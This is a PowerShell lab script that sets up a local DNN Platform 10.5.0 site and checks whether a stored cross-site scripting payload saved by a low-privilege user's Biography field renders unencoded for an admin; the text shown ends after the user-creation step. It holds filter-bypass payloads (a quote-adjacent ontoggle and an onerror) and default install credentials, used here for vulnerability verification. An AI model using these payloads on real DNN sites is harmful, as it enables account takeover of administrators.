# DNN B-D1 dynamic sink verification (31 Dec 2026) - OWN LAB / RUNNER ONLY.
# Question: does the quote-adjacent ontoggle payload that survives PortalSecurity
# InputFilter (NoScripting) render UNENCODED when a low-priv user's text profile
# property is viewed by an admin on DNN Platform 10.5.0?
# Route under test (no DB writes for the payload - DB is read-only verification):
#   1. Fresh DNN 10.5.0 install (pinned package, SQL Express, site :8082).
#   2. Admin (install-template default, lab only) creates a low-priv user via
#      PersonaBar Web API (registration is disabled in the default template).
#   3. Low-priv user logs in via the forms login and sets Biography through the
#      real profile-edit UI postback (ctl=Profile) - so the SAVE-side
#      InputFilter in DNNProfileProvider.UpdateUserProfile is exercised.
#   4. Admin session fetches every plausible profile-view route (social
#      ViewProfile page, any registered ViewProfile module control via ctl=,
#      admin EditUser page) and checks for the exact unencoded payload.
# Variants (sequential, same user/property): plain marker (render proof),
# space-separated ontoggle (strip expected), quote-adjacent onerror (strip
# expected), quote-adjacent ontoggle (positive). Harmless document.title only.
# Verdict: SINK-CONFIRMED / SINK-DEAD / BLOCKED (+ exact stage/reason).
# Output: out\trackB-dnn-ontoggle-sink.txt (+ out\sink-*.html page captures).
# Coordinator: copy to gh-lab/scripts/ and dispatch; this script pushes nothing.

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$OutDir = Join-Path (Get-Location) 'out'
New-Item -ItemType Directory -Force -Path $OutDir | Out-Null
$LogFile = Join-Path $OutDir 'trackB-dnn-ontoggle-sink.txt'
if (Test-Path $LogFile) { Remove-Item $LogFile -Force }

$Base = 'http://localhost:8082'
$DbName = 'DNNOntoggle'
$Conn = "Server=localhost\SQLEXPRESS;Database=$DbName;User ID=lab;Password=Lab!Pass2026;TrustServerCertificate=True"
$LowUser = 'trackbuser'
$LowPass = 'Lab!User2026x'

# Payload variants. Biography (Multi-line Text, length 0 = unlimited) is used
# because the positive payload is longer than City's 50-char limit.
$Variants = @(
    @{ Label = 'plain';   Value = 'TRACKB-PLAIN-MARKER'; Marker = 'TRACKB-PLAIN-MARKER' },
    @{ Label = 'space';   Value = '<details open ontoggle="document.title=''TRACKB-SPACE''">x</details>'; Marker = 'TRACKB-SPACE' },
    @{ Label = 'onerror'; Value = '<img src="x"onerror="document.title=''TRACKB-ONERROR''">'; Marker = 'TRACKB-ONERROR' },
    @{ Label = 'positive'; Value = '<details open="x"ontoggle="document.title=''TRACKB-MARKER''">x</details>'; Marker = 'TRACKB-MARKER' }
)

function Log($m) {
    $line = "[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'), $m
    Write-Host $line
    Add-Content -Path $LogFile -Value $line -Encoding utf8
}
function Snippet($body, $needle, $width) {
    if (-not $body) { return '' }
    $i = $body.IndexOf($needle)
    if ($i -lt 0) { return '' }
    $start = [Math]::Max(0, $i - $width)
    $len = [Math]::Min($body.Length - $start, $needle.Length + (2 * $width))
    return (($body.Substring($start, $len)) -replace '\s+', ' ')
}

# ---------- install helpers (adapted from gh-lab/scripts/dnn-residual.ps1 Phase A) ----------
function Enable-Iis {
    $features = @('IIS-WebServerRole','IIS-WebServer','IIS-CommonHttpFeatures','IIS-StaticContent','IIS-DefaultDocument','IIS-HttpErrors','IIS-RequestFiltering','IIS-NetFxExtensibility45','IIS-ISAPIExtensions','IIS-ISAPIFilter','IIS-ASPNET45','IIS-ApplicationDevelopment','IIS-Security','IIS-WindowsAuthentication')
    foreach ($f in $features) {
        try { Enable-WindowsOptionalFeature -Online -FeatureName $f -All -NoRestart -ErrorAction Stop | Out-Null }
        catch { Log "feature FAILED ${f}: $($_.Exception.Message)" }
    }
    $svc = Get-Service W3SVC -ErrorAction SilentlyContinue
    if ($svc -and $svc.Status -ne 'Running') { Start-Service W3SVC }
    Log "W3SVC: $((Get-Service W3SVC -ErrorAction SilentlyContinue).Status)"
}
function Find-SqlCmd {
    $c = Get-Command sqlcmd -ErrorAction SilentlyContinue
    if ($c) { return $c.Source }
    $hits = Get-ChildItem 'C:\Program Files\Microsoft SQL Server' -Recurse -Filter 'SQLCMD.EXE' -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($hits) { return $hits.FullName }
    return $null
}
$SaPassword = 'Lab!Sql2026x'
function Install-SqlExpress {
    $svcName = 'MSSQL$SQLEXPRESS'
    $svc = Get-Service $svcName -ErrorAction SilentlyContinue
    if ($svc) {
        if ($svc.Status -ne 'Running') { try { Start-Service $svcName -ErrorAction Stop } catch { Log "start SQLEXPRESS failed: $($_.Exception.Message)" } }
        Log "SQLEXPRESS service: $((Get-Service $svcName -ErrorAction SilentlyContinue).Status)"
        return ((Get-Service $svcName -ErrorAction SilentlyContinue).Status -eq 'Running')
    }
    Log 'no SQLEXPRESS instance - installing SQL Server 2022 Express from Microsoft download...'
    $exe = 'C:\lab\SQLEXPR_x64_ENU.exe'
    New-Item -ItemType Directory -Force -Path 'C:\lab' | Out-Null
    if (-not (Test-Path $exe)) {
        $urls = @(
            'https://download.microsoft.com/download/3/8/d/38de7036-2433-4207-8eae-06e247e17b25/SQLEXPR_x64_ENU.exe',
            'https://download.microsoft.com/download/7/c/1/7c14e92e-bdcb-4f89-b7c5-48f0da24888f/SQLEXPR_x64_ENU.exe'
        )
        foreach ($u in $urls) {
            try {
                Log "downloading SQL Express installer: $u"
                Invoke-WebRequest -Uri $u -OutFile $exe -TimeoutSec 1200 -UseBasicParsing
                if ((Get-Item $exe).Length -gt 100MB) { Log "installer downloaded: $([Math]::Round((Get-Item $exe).Length/1MB,1)) MB"; break }
                Log 'downloaded file too small - trying next URL'; Remove-Item $exe -Force -ErrorAction SilentlyContinue
            } catch { Log "download failed ($u): $($_.Exception.Message)" }
        }
    }
    if (-not (Test-Path $exe)) {
        Log 'direct download failed - trying chocolatey package sql-server-express'
        $choco = Get-Command choco -ErrorAction SilentlyContinue
        if ($choco) { & choco install sql-server-express -y --no-progress 2>&1 | ForEach-Object { Log "choco: $_" } }
    } else {
        $args = "/Q /ACTION=Install /FEATURES=SQLENGINE /INSTANCENAME=SQLEXPRESS /SQLSVCACCOUNT=`"NT AUTHORITY\SYSTEM`" /SQLSYSADMINACCOUNTS=`"BUILTIN\Administrators`" /IACCEPTSQLSERVERLICENSETERMS /SECURITYMODE=SQL /SAPWD=$SaPassword /TCPENABLED=1 /NPENABLED=1 /SQLSVCSTARTUPTYPE=Automatic /HIDECONSOLE"
        Log 'running SQL Express setup (unattended, several minutes)...'
        $p = Start-Process -FilePath $exe -ArgumentList $args -Wait -PassThru -NoNewWindow
        Log "SQL Express setup exit code: $($p.ExitCode) (0 or 3010 = ok)"
    }
    for ($i = 1; $i -le 30; $i++) {
        $svc = Get-Service $svcName -ErrorAction SilentlyContinue
        if ($svc) {
            if ($svc.Status -ne 'Running') { try { Start-Service $svcName -ErrorAction Stop } catch {} }
            if ((Get-Service $svcName).Status -eq 'Running') { Log "SQLEXPRESS running (poll $i)"; return $true }
        }
        Start-Sleep -Seconds 10
    }
    Log 'SQLEXPRESS service never reached Running state'
    return $false
}
function Setup-SqlDb($dbName) {
    $sqlcmd = Find-SqlCmd
    if (-not $sqlcmd) { Log 'sqlcmd NOT FOUND'; return $false }
    Log "sqlcmd: $sqlcmd"
    foreach ($s in (Get-Service 'MSSQL*' -ErrorAction SilentlyContinue)) {
        Log "service $($s.Name): $($s.Status)"
        if ($s.Status -ne 'Running') { try { Start-Service $s.Name -ErrorAction Stop; Log "started $($s.Name)" } catch { Log "start FAILED $($s.Name): $($_.Exception.Message)" } }
    }
    Start-Sleep -Seconds 5
    # Fresh lab DB every run (runner-local only): drop a previous run's DB so the
    # install below is a genuine clean 10.5.0 install, not an upgrade/no-op.
    $q0 = "IF DB_ID('$dbName') IS NOT NULL BEGIN ALTER DATABASE [$dbName] SET SINGLE_USER WITH ROLLBACK IMMEDIATE; DROP DATABASE [$dbName]; END"
    $out0 = & $sqlcmd -E -S 'localhost\SQLEXPRESS' -Q $q0 -b 2>&1
    Log "sql drop-if-exists exit=$LASTEXITCODE out=$($out0 -join ' ')"
    $q1 = "CREATE DATABASE [$dbName]; IF NOT EXISTS (SELECT 1 FROM sys.server_principals WHERE name='lab') CREATE LOGIN [lab] WITH PASSWORD='Lab!Pass2026', CHECK_POLICY=OFF;"
    $out1 = & $sqlcmd -E -S 'localhost\SQLEXPRESS' -Q $q1 -b 2>&1
    Log "sql setup (server-level) exit=$LASTEXITCODE out=$($out1 -join ' ')"
    if ($LASTEXITCODE -ne 0) { return $false }
    $q2 = "IF NOT EXISTS (SELECT 1 FROM sys.database_principals WHERE name='lab') CREATE USER [lab] FOR LOGIN [lab]; ALTER ROLE db_owner ADD MEMBER [lab];"
    $out2 = & $sqlcmd -E -S 'localhost\SQLEXPRESS' -d $dbName -Q $q2 -b 2>&1
    Log "sql setup (db-level) exit=$LASTEXITCODE out=$($out2 -join ' ')"
    return ($LASTEXITCODE -eq 0)
}
function Deploy-DnnCopy($dir, $zipPath, $conn) {
    if (Test-Path $dir) { Remove-Item $dir -Recurse -Force -ErrorAction SilentlyContinue }
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
    Expand-Archive -Path $zipPath -DestinationPath $dir -Force
    $cfgPath = Join-Path $dir 'web.config'
    $cfg = Get-Content $cfgPath -Raw
    $cfg = [regex]::Replace($cfg, '(<add name="SiteSqlServer" connectionString=")[^"]*(")', "`${1}$conn`${2}")
    $cfg = [regex]::Replace($cfg, '(<add key="SiteSqlServer" value=")[^"]*(")', "`${1}$conn`${2}")
    Set-Content $cfgPath $cfg -Encoding UTF8
    return $cfgPath
}
function Start-DnnSite($name, $pool, $port, $dir) {
    Import-Module WebAdministration
    if (Get-Website -Name $name -ErrorAction SilentlyContinue) { Remove-Website -Name $name }
    if (Get-ChildItem IIS:\AppPools | Where-Object { $_.Name -eq $pool }) { Remove-WebAppPool -Name $pool }
    New-WebAppPool -Name $pool | Out-Null
    Set-ItemProperty "IIS:\AppPools\$pool" -Name managedRuntimeVersion -Value 'v4.0'
    Set-ItemProperty "IIS:\AppPools\$pool" -Name managedPipelineMode -Value 'Integrated'
    New-Website -Name $name -Port $port -PhysicalPath $dir -ApplicationPool $pool | Out-Null
    $a1 = icacls $dir /grant "IIS AppPool\${pool}:(OI)(CI)M" /T /C 2>&1 | Select-Object -Last 1
    Log "icacls $name pool grant: $a1"
    $a2 = icacls $dir /grant 'NETWORK SERVICE:(OI)(CI)M' 'IIS_IUSRS:(OI)(CI)M' /T /C 2>&1 | Select-Object -Last 1
    Log "icacls $name service grant: $a2"
    attrib -R "$dir\*" /S 2>$null | Out-Null
    Start-Website -Name $name
    Log "site $name on :$port started (dir $dir)"
}

# ---------- HTTP + WebForms helpers ----------
function Req($method, $url, $session, $body, $headers, $contentType, $timeout) {
    if (-not $timeout) { $timeout = 120 }
    $params = @{
        Uri = $url; Method = $method; UseBasicParsing = $true; TimeoutSec = $timeout
        MaximumRedirection = 10; Headers = @{ 'User-Agent' = 'Mozilla/5.0 (lab sink check)' }
    }
    if ($session) { $params.WebSession = $session }
    if ($null -ne $body) { $params.Body = $body }
    if ($contentType) { $params.ContentType = $contentType }
    if ($headers) { foreach ($k in $headers.Keys) { $params.Headers[$k] = $headers[$k] } }
    try {
        $r = Invoke-WebRequest @params
        $final = ''
        try { $final = $r.BaseResponse.ResponseUri.AbsoluteUri } catch {}
        return @{ Status = [int]$r.StatusCode; Body = [string]$r.Content; FinalUrl = $final; Error = '' }
    } catch {
        $status = 0; $respBody = ''; $final = ''
        if ($_.Exception.Response) {
            try { $status = [int]$_.Exception.Response.StatusCode } catch {}
            try { $final = $_.Exception.Response.ResponseUri.AbsoluteUri } catch {}
            try { $sr = New-Object IO.StreamReader($_.Exception.Response.GetResponseStream()); $respBody = $sr.ReadToEnd() } catch {}
        }
        if (-not $respBody -and $_.ErrorDetails) { $respBody = [string]$_.ErrorDetails.Message }
        return @{ Status = $status; Body = $respBody; FinalUrl = $final; Error = $_.Exception.Message }
    }
}
function Get-Attr($tag, $name) {
    $m = [regex]::Match($tag, "(?i)\b$name\s*=\s*""([^""]*)""")
    if ($m.Success) { return [System.Net.WebUtility]::HtmlDecode($m.Groups[1].Value) }
    $m = [regex]::Match($tag, "(?i)\b$name\s*=\s*'([^']*)'")
    if ($m.Success) { return [System.Net.WebUtility]::HtmlDecode($m.Groups[1].Value) }
    return $null
}
function Parse-FormFields($html) {
    $fields = [ordered]@{}
    foreach ($m in [regex]::Matches($html, '(?is)<input\b[^>]*>')) {
        $tag = $m.Value
        $name = Get-Attr $tag 'name'; if (-not $name) { continue }
        $type = Get-Attr $tag 'type'; if (-not $type) { $type = 'text' }
        $type = $type.ToLower()
        if ($type -in @('submit','button','image','file','reset')) { continue }
        if (($type -eq 'checkbox' -or $type -eq 'radio') -and $tag -notmatch '(?i)\bchecked\b') { continue }
        $val = Get-Attr $tag 'value'; if ($null -eq $val) { $val = '' }
        $fields[$name] = $val
    }
    foreach ($m in [regex]::Matches($html, '(?is)<textarea\b([^>]*)>(.*?)</textarea>')) {
        $name = Get-Attr $m.Groups[1].Value 'name'; if (-not $name) { continue }
        $fields[$name] = [System.Net.WebUtility]::HtmlDecode($m.Groups[2].Value)
    }
    foreach ($m in [regex]::Matches($html, '(?is)<select\b([^>]*)>(.*?)</select>')) {
        $name = Get-Attr $m.Groups[1].Value 'name'; if (-not $name) { continue }
        $chosen = $null; $first = $null
        foreach ($o in [regex]::Matches($m.Groups[2].Value, '(?is)<option\b([^>]*)>')) {
            $v = Get-Attr $o.Groups[1].Value 'value'; if ($null -eq $v) { $v = '' }
            if ($null -eq $first) { $first = $v }
            if ($o.Groups[1].Value -match '(?i)\bselected\b') { $chosen = $v; break }
        }
        if ($null -eq $chosen) { $chosen = $first }
        if ($null -eq $chosen) { $chosen = '' }
        $fields[$name] = $chosen
    }
    return $fields
}
function Get-FormAction($html, $pageUrl) {
    $m = [regex]::Match($html, '(?is)<form\b[^>]*\baction\s*=\s*"([^"]*)"')
    if (-not $m.Success) { return $pageUrl }
    $action = [System.Net.WebUtility]::HtmlDecode($m.Groups[1].Value)
    if (-not $action) { return $pageUrl }
    try { return (New-Object System.Uri((New-Object System.Uri($pageUrl)), $action)).AbsoluteUri } catch { return $pageUrl }
}
function Get-PostBackTargets($html) {
    # ASP.NET LinkButton hrefs render in several shapes:
    #   javascript:__doPostBack('dnn$ctr$...$cmdLogin','')
    #   javascript:WebForm_DoPostBackWithOptions(new WebForm_PostBackOptions(&quot;dnn$ctr$...$cmdLogin&quot;, &quot;&quot;, true, ...))
    # Run 52867438460 failed exactly here: only the first shape was parsed, so
    # postbackTargets was empty and the login POST carried no __EVENTTARGET -
    # the server just re-rendered the login page. Parse all shapes.
    $targets = @()
    $decoded = [System.Net.WebUtility]::HtmlDecode($html)
    $patterns = @(
        "__doPostBack\('([^']+)'",
        '__doPostBack\("([^"]+)"',
        "WebForm_PostBackOptions\('([^']+)'",
        'WebForm_PostBackOptions\("([^"]+)"'
    )
    foreach ($pat in $patterns) {
        foreach ($m in [regex]::Matches($decoded, $pat)) {
            if ($targets -notcontains $m.Groups[1].Value) { $targets += $m.Groups[1].Value }
        }
    }
    return $targets
}
function New-Session { return New-Object Microsoft.PowerShell.Commands.WebRequestSession }
function Cookie-Names($session) {
    try {
        $cookies = $session.Cookies.GetCookies((New-Object System.Uri($Base)))
        return (($cookies | ForEach-Object { $_.Name }) -join ',')
    } catch { return '(unreadable)' }
}
function Login-User($username, $password, $newPassword) {
    # DNN default authentication: ctl=Login host control
    # (DesktopModules/Admin/Authentication/Login.ascx) hosting the DNN auth
    # provider control (DesktopModules/AuthenticationServices/DNN/Login.ascx):
    # txtUsername/txtPassword + cmdLogin LinkButton. The LinkButton href is
    # WebForm_DoPostBackWithOptions(new WebForm_PostBackOptions(&quot;...cmdLogin&quot;,...))
    # - run 52867438460 parsed only __doPostBack('...') so __EVENTTARGET was
    # never set and login silently re-rendered. Fixed parser + derived-target
    # fallback (txtUsername field name with cmdLogin substituted) + captures.
    foreach ($loginUrl in @("$Base/Login", "$Base/Default.aspx?ctl=Login")) {
        # Probe once to learn field names / candidate targets for this URL.
        $probeSession = New-Session
        $g = Req 'GET' $loginUrl $probeSession $null $null $null 120
        Log "login GET $loginUrl status=$($g.Status) len=$($g.Body.Length) final=$($g.FinalUrl)"
        if ($g.Body -notmatch 'txtUsername') { Log '  no txtUsername field on this page - trying next login URL'; continue }
        $probeFields = Parse-FormFields $g.Body
        $userField = $null; $passField = $null
        foreach ($k in @($probeFields.Keys)) {
            if ($k -match 'txtUsername$') { $userField = $k }
            if ($k -match 'txtPassword$') { $passField = $k }
        }
        Log "  fieldNames=$($probeFields.Keys -join ' | ')"
        if (-not $userField -or -not $passField) { Log "  username/password fields not found (user=$userField pass=$passField)"; continue }
        $targets = @(Get-PostBackTargets $g.Body)
        $candidates = @()
        foreach ($t in $targets) { if ($t -match 'cmdLogin' -and $candidates -notcontains $t) { $candidates += $t } }
        $derived = $userField -replace 'txtUsername$', 'cmdLogin'
        if ($candidates -notcontains $derived) { $candidates += $derived }
        Log "  fields=$($probeFields.Count) postbackTargets=$($targets -join ' | ') loginCandidates=$($candidates -join ' | ')"
        Set-Content -Path (Join-Path $OutDir "login-get-$username.html") -Value $g.Body -Encoding utf8

        foreach ($loginTarget in $candidates) {
            $session = New-Session
            $g2 = Req 'GET' $loginUrl $session $null $null $null 120
            $fields = Parse-FormFields $g2.Body
            $fields[$userField] = $username
            $fields[$passField] = $password
            $fields['__EVENTTARGET'] = $loginTarget
            $fields['__EVENTARGUMENT'] = ''
            $action = Get-FormAction $g2.Body $(if ($g2.FinalUrl) { $g2.FinalUrl } else { $loginUrl })
            $p = Req 'POST' $action $session $fields $null 'application/x-www-form-urlencoded' 180
            $finalSafe = $p.FinalUrl -replace 'resetToken=[^&]*', 'resetToken=[redacted]'
            Log "login POST as $username target=$loginTarget status=$($p.Status) len=$($p.Body.Length) final=$finalSafe err=$($p.Error) cookies=$(Cookie-Names $session)"
            # Forced first-login password change (run 52869360560: host/dnnhost
            # authenticated but redirected to ctl=PasswordReset&forced=true;
            # only the host superuser exists after auto-install, no admin user).
            if ($newPassword -and ($p.FinalUrl -match 'PasswordReset' -or $p.Body -match 'cmdChangePassword')) {
                Log "  forced password change page - setting new lab password for $username"
                $rFields = Parse-FormFields $p.Body
                foreach ($k in @($rFields.Keys)) {
                    if ($k -match 'txtConfirmPassword$') { $rFields[$k] = $newPassword }
                    elseif ($k -match 'txtPassword$') { $rFields[$k] = $newPassword }
                }
                $rTargets = @(Get-PostBackTargets $p.Body)
                $changeTarget = $rTargets | Where-Object { $_ -match 'cmdChangePassword' } | Select-Object -First 1
                if (-not $changeTarget) { $changeTarget = 'dnn$ctr$PasswordReset$cmdChangePassword' }
                $rFields['__EVENTTARGET'] = $changeTarget
                $rFields['__EVENTARGUMENT'] = ''
                $rAction = Get-FormAction $p.Body $(if ($p.FinalUrl) { $p.FinalUrl } else { $loginUrl })
                $rp = Req 'POST' $rAction $session $rFields $null 'application/x-www-form-urlencoded' 180
                $rpFinalSafe = $rp.FinalUrl -replace 'resetToken=[^&]*', 'resetToken=[redacted]'
                Log "  password-change POST target=$changeTarget status=$($rp.Status) len=$($rp.Body.Length) final=$rpFinalSafe cookies=$(Cookie-Names $session)"
                Set-Content -Path (Join-Path $OutDir "password-change-$username.html") -Value $rp.Body -Encoding utf8
                $homePage = Req 'GET' "$Base/" $session $null $null $null 120
                $authed = ($homePage.Body -match '(?i)logout|logoff|PersonaBar') -or ((Cookie-Names $session) -match 'DOTNETNUKE')
                Log "  post-change verify GET / status=$($homePage.Status) len=$($homePage.Body.Length) authedMarkers=$authed cookies=$(Cookie-Names $session)"
                if ($authed -and $homePage.Body -notmatch 'txtUsername') { return @{ Session = $session; HomeBody = $homePage.Body } }
                Log "  not authed after password change - fresh login with new password"
                return Login-User $username $newPassword $null
            }
            Set-Content -Path (Join-Path $OutDir "login-post-$username.html") -Value $p.Body -Encoding utf8
            foreach ($needle in @('Login Failed','login failed','Invalid','locked','not authorized','Captcha')) {
                $snip = Snippet $p.Body $needle 90
                if ($snip) { Log "  postBody[$needle]: $snip" }
            }
            $homePage = Req 'GET' "$Base/" $session $null $null $null 120
            $authed = ($homePage.Body -match '(?i)logout|logoff|PersonaBar') -or ((Cookie-Names $session) -match 'DOTNETNUKE')
            Log "login verify GET / status=$($homePage.Status) len=$($homePage.Body.Length) authedMarkers=$authed cookies=$(Cookie-Names $session)"
            if ($authed -and $homePage.Body -notmatch 'txtUsername') { return @{ Session = $session; HomeBody = $homePage.Body } }
            Log "  login as $username target=$loginTarget did not verify"
        }
    }
    return $null
}
function Find-BioField($fields) {
    # Biography editor field vs its visibility dropdown: both names contain
    # 'Biography'. Prefer a name ending in Biography, then any Biography field
    # that is not a visibility control.
    $names = @($fields.Keys | Where-Object { $_ -match 'Biography' })
    $pick = $names | Where-Object { $_ -match 'Biography$' } | Select-Object -First 1
    if (-not $pick) { $pick = $names | Where-Object { $_ -notmatch '(?i)visibility' } | Select-Object -First 1 }
    if (-not $pick) { $pick = $names | Select-Object -First 1 }
    return $pick
}
function Get-AntiForgeryToken($html) {
    $m = [regex]::Match($html, '(?is)<input\b[^>]*name="__RequestVerificationToken"[^>]*>')
    if ($m.Success) { return Get-Attr $m.Value 'value' }
    return $null
}

# ---------- SQL read-only verification (payload is never DB-written) ----------
function Sql-Query($sql, $params) {
    $rows = @()
    $cn = New-Object System.Data.SqlClient.SqlConnection($Conn)
    try {
        $cn.Open()
        $cmd = $cn.CreateCommand(); $cmd.CommandText = $sql; $cmd.CommandTimeout = 60
        if ($params) { foreach ($k in $params.Keys) { [void]$cmd.Parameters.AddWithValue($k, $params[$k]) } }
        $reader = $cmd.ExecuteReader()
        while ($reader.Read()) {
            $row = @{}
            for ($i = 0; $i -lt $reader.FieldCount; $i++) {
                $v = $reader.GetValue($i)
                if ($v -is [System.DBNull]) { $v = $null }
                $row[$reader.GetName($i)] = $v
            }
            $rows += $row
        }
        $reader.Close()
    } catch {
        Log "SQL QUERY FAILED: $($_.Exception.Message) :: $sql"
    } finally { $cn.Close() }
    return ,$rows   # comma: keep array shape even for 0/1 rows
}
function Get-StoredBiography($userId, $defId) {
    $rows = Sql-Query 'SELECT PropertyValue FROM UserProfile WHERE UserID=@u AND PropertyDefinitionID=@d' @{ '@u' = $userId; '@d' = $defId }
    if ($rows.Count -eq 0) { return $null }
    return [string]$rows[0]['PropertyValue']
}

# ---------- main ----------
$verdict = 'BLOCKED'
$reason = 'not yet determined'
$stage = 'init'
try {
    Log '=== DNN B-D1 ontoggle sink verification (10.5.0, lab runner only) ==='
    foreach ($v in $Variants) { Log "variant $($v.Label): len=$($v.Value.Length) value=$($v.Value)" }
    Enable-Iis
    # Stop a previous run's site/pool on this runner so the DB drop and the
    # site-dir replace below are not fighting locked files/connections.
    try {
        Import-Module WebAdministration -ErrorAction Stop
        if (Get-Website -Name 'dnnSink' -ErrorAction SilentlyContinue) { Stop-Website -Name 'dnnSink' -ErrorAction SilentlyContinue }
        if (Get-ChildItem IIS:\AppPools -ErrorAction SilentlyContinue | Where-Object { $_.Name -eq 'dnnSinkPool' }) { Stop-WebAppPool -Name 'dnnSinkPool' -ErrorAction SilentlyContinue }
        Start-Sleep -Seconds 3
    } catch { Log "stop previous dnnSink site: $($_.Exception.Message)" }

    # Pinned package: version drift would invalidate the verdict, so no
    # "latest release" fallback - exact 10.5.0 asset or BLOCKED.
    $stage = 'download'
    $zipUrl = 'https://github.com/dnnsoftware/Dnn.Platform/releases/download/v10.5.0/DNN_Platform_10.5.0_Install.zip'
    Log "package (pinned): $zipUrl"
    New-Item -ItemType Directory -Force -Path 'C:\lab' | Out-Null
    $zipPath = 'C:\lab\dnn-10.5.0.zip'
    Invoke-WebRequest -Uri $zipUrl -OutFile $zipPath -TimeoutSec 900 -UseBasicParsing
    Log "downloaded $([Math]::Round((Get-Item $zipPath).Length/1MB,1)) MB sha256=$((Get-FileHash $zipPath -Algorithm SHA256).Hash.ToLower())"

    $stage = 'sql'
    if (-not (Install-SqlExpress)) { throw 'SQL Server Express install failed on runner' }
    if (-not (Setup-SqlDb $DbName)) { throw "$DbName database/login setup failed" }

    $stage = 'install'
    [void](Deploy-DnnCopy 'C:\inetpub\dnnSink' $zipPath $Conn)
    Start-DnnSite 'dnnSink' 'dnnSinkPool' 8082 'C:\inetpub\dnnSink'
    $ia = Req 'GET' "$Base/Install/Install.aspx" $null $null $null $null 180
    Log "Install.aspx GET status=$($ia.Status) len=$($ia.Body.Length)"
    $inst = Req 'GET' "$Base/Install/InstallWizard.aspx?culture=en-US&executeinstall=1" $null $null $null $null 1800
    Log "executeinstall status=$($inst.Status) len=$($inst.Body.Length) err=$($inst.Error)"
    $installed = $false
    for ($i = 1; $i -le 18; $i++) {
        $h = Req 'GET' "$Base/" $null $null $null $null 180
        Log "home poll $i status=$($h.Status) len=$($h.Body.Length) isWizard=$($h.Body -match 'InstallWizard') err=$($h.Error)"
        if ($h.Status -eq 200 -and $h.Body -notmatch 'InstallWizard') { $installed = $true; break }
        Start-Sleep -Seconds 10
    }
    if (-not $installed) { throw 'DNN install did not complete (home never served 200 non-wizard)' }

    $stage = 'version-check'
    $verRows = Sql-Query 'SELECT TOP 1 Major, Minor, Build FROM Version ORDER BY Major DESC, Minor DESC, Build DESC' $null
    $verText = if ($verRows.Count) { "$($verRows[0]['Major']).$($verRows[0]['Minor']).$($verRows[0]['Build'])" } else { '(no Version row)' }
    Log "DB Version table: $verText"
    if ($verText -ne '10.5.0') { throw "installed version is $verText, not 10.5.0 - verdict would not apply to B-D1" }

    # --- DB discovery (read-only): sink control registration, tabs, property defs ---
    $stage = 'discovery'
    $ctlRows = Sql-Query "SELECT ModuleControlID, ModuleDefID, ControlKey, ControlSrc FROM ModuleControls WHERE ControlSrc LIKE '%ViewProfile%' OR ControlKey IN ('Profile','Login','ViewProfile')" $null
    foreach ($r in $ctlRows) { Log "ModuleControl id=$($r['ModuleControlID']) defId=$($r['ModuleDefID']) key=$($r['ControlKey']) src=$($r['ControlSrc'])" }
    if ($ctlRows.Count -eq 0) { Log 'ModuleControls: NO ViewProfile/Profile/Login rows found' }
    $tabRows = Sql-Query 'SELECT TabID, TabName, TabPath FROM Tabs WHERE IsDeleted=0 ORDER BY TabID' $null
    $myProfileTabId = $null
    foreach ($r in $tabRows) {
        Log "Tab id=$($r['TabID']) name=$($r['TabName']) path=$($r['TabPath'])"
        if ([string]$r['TabPath'] -match 'MyProfile' -or [string]$r['TabName'] -eq 'My Profile') { $myProfileTabId = $r['TabID'] }
    }
    $uaRows = Sql-Query "SELECT tm.TabID, tm.ModuleID, md.DefinitionName FROM TabModules tm JOIN Modules m ON m.ModuleID=tm.ModuleID JOIN ModuleDefinitions md ON md.ModuleDefID=m.ModuleDefID WHERE md.DefinitionName LIKE '%User Account%'" $null
    foreach ($r in $uaRows) { Log "UserAccounts module placed: tabId=$($r['TabID']) moduleId=$($r['ModuleID']) def=$($r['DefinitionName'])" }
    $defRows = Sql-Query "SELECT PropertyDefinitionID, PropertyName, DataType, Length, DefaultVisibility, ReadOnly, Visible FROM ProfilePropertyDefinition WHERE PropertyName IN ('Biography','City') AND PortalID=0" $null
    $bioDefId = $null
    foreach ($r in $defRows) {
        Log "ProfileDef id=$($r['PropertyDefinitionID']) name=$($r['PropertyName']) dataType=$($r['DataType']) length=$($r['Length']) defaultVisibility=$($r['DefaultVisibility']) readOnly=$($r['ReadOnly']) visible=$($r['Visible'])"
        if ($r['PropertyName'] -eq 'Biography') { $bioDefId = $r['PropertyDefinitionID'] }
    }
    if (-not $bioDefId) { throw 'Biography profile property definition not found for portal 0' }

    $dbUsers = Sql-Query 'SELECT UserID, Username, IsSuperUser FROM Users ORDER BY UserID' $null
    foreach ($r in $dbUsers) { Log "DB user id=$($r['UserID']) username=$($r['Username']) isSuperUser=$($r['IsSuperUser'])" }

    # --- admin login (install-template defaults; lab only, passwords not logged) ---
    $stage = 'admin-login'
    $admin = Login-User 'host' 'dnnhost' 'Lab!Host2026x'
    if (-not $admin) { Log 'host login failed - trying portal admin default'; $admin = Login-User 'admin' 'dnnadmin' 'Lab!Admin2026x' }
    if (-not $admin) { throw 'admin login failed with install-template defaults (host/admin) - check install template credentials' }
    $adminSession = $admin.Session

    # --- create low-priv user via PersonaBar Web API ---
    # Default template has userregistration=0 (disabled), so self-registration
    # is not the attacker route; an admin-created ordinary account is the
    # low-priv principal. The payload save below is still the low-priv UI.
    $stage = 'create-lowpriv-user'
    $afToken = Get-AntiForgeryToken $admin.HomeBody
    if (-not $afToken) {
        $homeAgain = Req 'GET' "$Base/" $adminSession $null $null $null 120
        $afToken = Get-AntiForgeryToken $homeAgain.Body
    }
    Log "anti-forgery token present: $([bool]$afToken)"
    $createBody = @{
        firstName = 'Track'; lastName = 'Bee'; email = 'trackbuser@lab.invalid'
        userName = $LowUser; password = $LowPass; authorize = $true; notify = $false; randomPassword = $false
    } | ConvertTo-Json -Compress
    $created = $false
    $headerSets = @()
    if ($afToken) {
        $headerSets += @{ 'RequestVerificationToken' = $afToken }
        if ($myProfileTabId) { $headerSets += @{ 'RequestVerificationToken' = $afToken; 'TabId' = "$myProfileTabId"; 'ModuleId' = '-1' } }
    } else {
        $headerSets += @{}
    }
    foreach ($hs in $headerSets) {
        if ($created) { break }
        $resp = Req 'POST' "$Base/API/PersonaBar/Users/CreateUser" $adminSession $createBody $hs 'application/json' 120
        Log "CreateUser API status=$($resp.Status) body=$((($resp.Body) -replace '\s+',' ').Substring(0,[Math]::Min(400,$resp.Body.Length))) err=$($resp.Error)"
        if ($resp.Status -eq 200) { $created = $true }
    }
